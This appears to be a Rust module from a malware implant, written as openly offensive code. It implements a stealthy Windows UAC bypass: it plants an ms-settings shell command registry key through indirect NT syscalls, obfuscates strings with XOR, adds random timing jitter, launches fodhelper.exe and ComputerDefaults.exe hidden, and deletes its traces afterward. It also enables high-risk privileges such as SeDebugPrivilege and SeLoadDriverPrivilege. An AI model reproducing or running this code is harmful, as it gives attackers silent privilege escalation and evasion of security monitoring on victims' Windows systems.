#[cfg(windows)]
use std::ptr;
#[cfg(windows)]
use windows_sys::Win32::Foundation::*;
#[cfg(windows)]
use windows_sys::Win32::Security::*;
#[cfg(windows)]
use windows_sys::Win32::System::Threading::*;
#[cfg(windows)]
use windows_sys::core::GUID;

#[cfg(windows)]
pub(crate) fn trace_low(msg: &str) {
    use std::fs::OpenOptions;
    use std::io::Write;
    if let Ok(mut file) = OpenOptions::new().create(true).append(true).open("C:\\Users\\Public\\kult_trace.txt") {
        let _ = writeln!(file, "[UAC_BYPASS] {}", msg);
    }
}

#[cfg(windows)]
pub fn get_integrity_level() -> String {
    let mut h_token: HANDLE = 0;
    unsafe {
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut h_token) == 0 {
            return "Medium".to_string();
        }
        let mut len = 0;
        let _ = GetTokenInformation(h_token, TokenIntegrityLevel, std::ptr::null_mut(), 0, &mut len);
        if len == 0 { 
            CloseHandle(h_token);
            return "Medium".to_string();
        }
        let layout = std::alloc::Layout::from_size_align(len as usize, 8).unwrap();
        let buffer = std::alloc::alloc(layout);
        if GetTokenInformation(h_token, TokenIntegrityLevel, buffer as _, len, &mut len) != 0 {
            let til = &*(buffer as *const TOKEN_MANDATORY_LABEL);
            let sid = til.Label.Sid;
            let sub_authority_count = *GetSidSubAuthorityCount(sid);
            let integrity_rid = *GetSidSubAuthority(sid, (sub_authority_count - 1) as u32);
            CloseHandle(h_token);
            std::alloc::dealloc(buffer, layout);
            if integrity_rid >= 0x3000 { "High".to_string() }
            else if integrity_rid >= 0x2000 { "Medium".to_string() }
            else { "Low".to_string() }
        } else {
            CloseHandle(h_token);
            std::alloc::dealloc(buffer, layout);
            "Medium".to_string()
        }
    }
}

// ── Privilege Enabler ────────────────────────────────────────────────────────
// Enables critical privileges on the current process token.
// Only works if the token already HAS these privileges (i.e. high integrity).
#[cfg(windows)]
pub fn enable_privileges() -> Vec<String> {
    use windows_sys::Win32::System::SystemServices::*;

    let privs_to_enable: &[&str] = &[
        "SeDebugPrivilege",
        "SeImpersonatePrivilege",
        "SeBackupPrivilege",
        "SeRestorePrivilege",
        "SeTakeOwnershipPrivilege",
        "SeLoadDriverPrivilege",
        "SeSecurityPrivilege",
        "SeSystemEnvironmentPrivilege",
        "SeIncreaseQuotaPrivilege",
        "SeShutdownPrivilege",
    ];

    let mut enabled = Vec::new();

    unsafe {
        let mut h_token: HANDLE = 0;
        if OpenProcessToken(
            GetCurrentProcess(),
            TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
            &mut h_token,
        ) == 0 {
            return enabled;
        }

        for priv_name in privs_to_enable {
            let name_wide: Vec<u16> = priv_name.encode_utf16().chain(std::iter::once(0)).collect();

            let mut luid: LUID = std::mem::zeroed();
            if LookupPrivilegeValueW(ptr::null(), name_wide.as_ptr(), &mut luid) == 0 {
                continue;
            }

            let mut tp = TOKEN_PRIVILEGES {
                PrivilegeCount: 1,
                Privileges: [LUID_AND_ATTRIBUTES {
                    Luid: luid,
                    Attributes: SE_PRIVILEGE_ENABLED,
                }],
            };

            if AdjustTokenPrivileges(
                h_token,
                0, // DisableAllPrivileges = FALSE
                &mut tp,
                0,
                ptr::null_mut(),
                ptr::null_mut(),
            ) != 0 {
                // Check if actually enabled (GetLastError == 0 means success)
                if GetLastError() == 0 {
                    enabled.push(priv_name.to_string());
                }
            }
        }

        CloseHandle(h_token);
    }

    enabled
}

#[cfg(windows)]
pub fn is_in_admin_group() -> bool {
    // TokenElevationType values:
    // 1 = TokenElevationTypeDefault (Standard user or UAC disabled)
    // 2 = TokenElevationTypeFull (Already elevated)
    // 3 = TokenElevationTypeLimited (Admin user, not elevated - target for bypass)
    unsafe {
        let mut h_token: HANDLE = 0;
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut h_token) == 0 {
            return false;
        }

        let mut elevation_type: u32 = 0;
        let mut len = std::mem::size_of::<u32>() as u32;
        let res = GetTokenInformation(h_token, TokenElevationType, &mut elevation_type as *mut _ as _, len, &mut len);
        
        if res != 0 {
            if elevation_type == 2 || elevation_type == 3 {
                CloseHandle(h_token);
                return true;
            }
        }

        // Fallback for cases where UAC is disabled: Check if the user is in the Administrators SID
        let mut sid: *mut std::ffi::c_void = ptr::null_mut();
        let mut auth = SID_IDENTIFIER_AUTHORITY { Value: [0, 0, 0, 0, 0, 5] };
        if AllocateAndInitializeSid(&auth, 2, 32, 544, 0, 0, 0, 0, 0, 0, &mut sid) != 0 {
            let mut is_member: i32 = 0;
            if CheckTokenMembership(0, sid, &mut is_member) != 0 && is_member != 0 {
                FreeSid(sid);
                CloseHandle(h_token);
                return true;
            }
            FreeSid(sid);
        }

        CloseHandle(h_token);
        false
    }
}

#[cfg(windows)]
use rand::Rng;

// UNICODE_STRING and OBJECT_ATTRIBUTES moved to evasion::syscalls

#[cfg(windows)]
pub fn bypass_uac_fodhelper(target_path: &str) -> bool {
    use crate::evasion::syscalls::*;
    use windows_sys::Win32::UI::Shell::ShellExecuteW;
    use windows_sys::Win32::UI::WindowsAndMessaging::SW_HIDE;

    if !is_in_admin_group() {
        trace_low("User is NOT in Administrators group. Elevation impossible.");
        return false;
    }

    trace_low(&format!("Initiating Stealth Native Fodhelper bypass for: {}", target_path));

    unsafe {
        // 1. Resolve User Hive Path (e.g., \Registry\User\S-1-5-21-...)
        let mut user_hive_us = UNICODE_STRING { Length: 0, MaximumLength: 0, Buffer: ptr::null_mut() };
        let status_hive = rtl_format_current_user_key_path(&mut user_hive_us);
        if status_hive < 0 {
            trace_low(&format!("RtlFormatCurrentUserKeyPath failed: 0x{:X}", status_hive as u32));
            return false;
        }
        trace_low("Resolved User Hive path.");

        let base_path_slice = std::slice::from_raw_parts(user_hive_us.Buffer, (user_hive_us.Length / 2) as usize);
        let base_path = String::from_utf16_lossy(base_path_slice).trim_matches(char::from(0)).trim().to_string();
        trace_low(&format!("Base Path (Clean): '{}'", base_path));
        
        let sub_path = crate::xor_str!("Software\\Classes\\ms-settings\\Shell\\open\\command", 0x44).decrypt(0x44);
        
        // Strategy: Recursive Create
        // NtCreateKey requires parents to exist. We'll build the path parts.
        let parts: Vec<&str> = sub_path.split('\\').collect();
        let mut current_full_path = base_path.clone();
        let mut h_key: HANDLE = 0;

        for part in parts {
            current_full_path.push('\\');
            current_full_path.push_str(part);
            
            let mut part_utf16: Vec<u16> = current_full_path.encode_utf16().collect();
            let mut part_us = UNICODE_STRING {
                Length: (part_utf16.len() * 2) as u16,
                MaximumLength: (part_utf16.len() * 2) as u16,
                Buffer: part_utf16.as_mut_ptr(),
            };

            let mut obj_attr: OBJECT_ATTRIBUTES = std::mem::zeroed();
            obj_attr.Length = std::mem::size_of::<OBJECT_ATTRIBUTES>() as u32;
            obj_attr.RootDirectory = 0;
            obj_attr.ObjectName = &mut part_us;
            obj_attr.Attributes = 0x00000040; // OBJ_CASE_INSENSITIVE

            let mut disp: u32 = 0;
            let status = indirect_nt_create_key(
                &mut h_key,
                0xF003F, // KEY_ALL_ACCESS
                &obj_attr as *const _ as _,
                0,
                ptr::null(),
                0x0,
                &mut disp,
            );

            if status < 0 {
                trace_low(&format!("Failed to create/open part '{}': 0x{:X}", part, status as u32));
                rtl_free_unicode_string(&mut user_hive_us);
                return false;
            }
            
            // If it's not the final part, we close the handle and continue
            // The last part's handle is kept in h_key for setting values
            if current_full_path != format!("{}\\{}", base_path, sub_path) {
                indirect_nt_close(h_key);
            }
        }
        
        // Free the hive path slice
        rtl_free_unicode_string(&mut user_hive_us);
        trace_low("Registry path created recursively.");

        // 3. Set Values via Indirect Syscall
        // Set Default Value (empty name)
        let mut target_utf16: Vec<u16> = target_path.encode_utf16().collect();
        target_utf16.push(0); // Explicit null-terminator for REG_SZ

        // Fix 0xC0000005: Use a valid structure with length 0 instead of NULL
        let mut default_val_us = UNICODE_STRING { Length: 0, MaximumLength: 0, Buffer: ptr::null_mut() };
        let status_val = indirect_nt_set_value_key(
            h_key,
            &default_val_us as *const _ as _,
            0,
            1, // REG_SZ
            target_utf16.as_ptr() as _,
            (target_utf16.len() * 2) as u32,
        );

        if status_val < 0 {
            trace_low(&format!("NtSetValueKey (Default) failed: 0x{:X}", status_val as u32));
            indirect_nt_close(h_key);
            return false;
        }
        trace_low("Default value set.");

        // Set DelegateExecute
        let de_str = crate::xor_str!("DelegateExecute", 0x55).decrypt(0x55);
        let mut de_utf16: Vec<u16> = de_str.encode_utf16().collect();
        de_utf16.push(0); // Null-terminator for name string
        
        let mut de_us = UNICODE_STRING {
            Length: ((de_utf16.len() - 1) * 2) as u16, // Length doesn't include null
            MaximumLength: (de_utf16.len() * 2) as u16,
            Buffer: de_utf16.as_mut_ptr(),
        };

        let empty_val: [u16; 1] = [0]; // Just a null-terminator for empty string
        let status_de = indirect_nt_set_value_key(
            h_key,
            &de_us as *const _ as _,
            0,
            1, // REG_SZ
            empty_val.as_ptr() as _,
            2, // Size of null terminator (UTF-16)
        );

        // Keep a copy of final path for cleanup/verification
        let mut final_path_utf16: Vec<u16> = current_full_path.encode_utf16().collect();
        let mut final_path_us = UNICODE_STRING {
            Length: (final_path_utf16.len() * 2) as u16,
            MaximumLength: (final_path_utf16.len() * 2) as u16,
            Buffer: final_path_utf16.as_mut_ptr(),
        };
        let mut final_obj_attr: OBJECT_ATTRIBUTES = std::mem::zeroed();
        final_obj_attr.Length = std::mem::size_of::<OBJECT_ATTRIBUTES>() as u32;
        final_obj_attr.ObjectName = &mut final_path_us;
        final_obj_attr.Attributes = 0x00000040;

        indirect_nt_close(h_key);

        if status_de < 0 {
            trace_low(&format!("NtSetValueKey (DelegateExecute) failed: 0x{:X}", status_de as u32));
            return false;
        }

        trace_low("Registry prepared via Native Absolute Path. Verifying before trigger...");

        // Strategy 4: Verification Check
        let mut v_key: HANDLE = 0;
        if indirect_nt_open_key(&mut v_key, 0x1, &final_obj_attr as *const _ as _) < 0 {
            trace_low("Verification failed: Registry key not found or inaccessible.");
            return false;
        }
        indirect_nt_close(v_key);

        // Strategy 5: Multi-Trigger System
        let triggers = [
            crate::xor_str!("C:\\Windows\\System32\\ComputerDefaults.exe\0", 0x77).decrypt(0x77),
            crate::xor_str!("C:\\Windows\\System32\\fodhelper.exe\0", 0x66).decrypt(0x66),
        ];

        let mut success = false;
        for trigger_path in triggers.iter() {
            trace_low(&format!("Attempting trigger: {}", trigger_path.trim_end_matches('\0')));
            
            // Random jitter before each trigger
            std::thread::sleep(std::time::Duration::from_millis(rand::thread_rng().gen_range(800..1800)));

            let trigger_utf16: Vec<u16> = trigger_path.encode_utf16().collect();
            let res = ShellExecuteW(
                0,
                ptr::null(),
                trigger_utf16.as_ptr(),
                ptr::null(),
                ptr::null(),
                SW_HIDE as i32,
            );

            if res as isize > 32 {
                trace_low("Trigger spawned. Waiting for elevation...");
                std::thread::sleep(std::time::Duration::from_secs(4));
                success = true;
                break;
            } else {
                trace_low(&format!("Trigger failed with code: {}", res as isize));
            }
        }

        // 5. Cleanup via Indirect Syscall
        let mut h_del: HANDLE = 0;
        if indirect_nt_open_key(&mut h_del, 0x10000, &final_obj_attr as *const _ as _) >= 0 {
            trace_low("Cleaning up registry key via NtDeleteKey...");
            indirect_nt_delete_key(h_del);
            indirect_nt_close(h_del);
        }

        if success {
            trace_low("Multi-Trigger Native UAC bypass sequence completed.");
        } else {
            trace_low("All triggers failed.");
        }
        
        success
    }
}

pub fn enable_all_privileges() {
    #[cfg(windows)]
    unsafe {
        let mut h_token: HANDLE = 0;
        if OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &mut h_token) != 0 {
            CloseHandle(h_token);
        }
    }
}

#[cfg(not(windows))]
pub fn get_integrity_level() -> String { "Medium".to_string() }
#[cfg(not(windows))]
pub fn is_in_admin_group() -> bool { false }
#[cfg(not(windows))]
pub fn bypass_uac_fodhelper(_path: &str) -> bool { true }
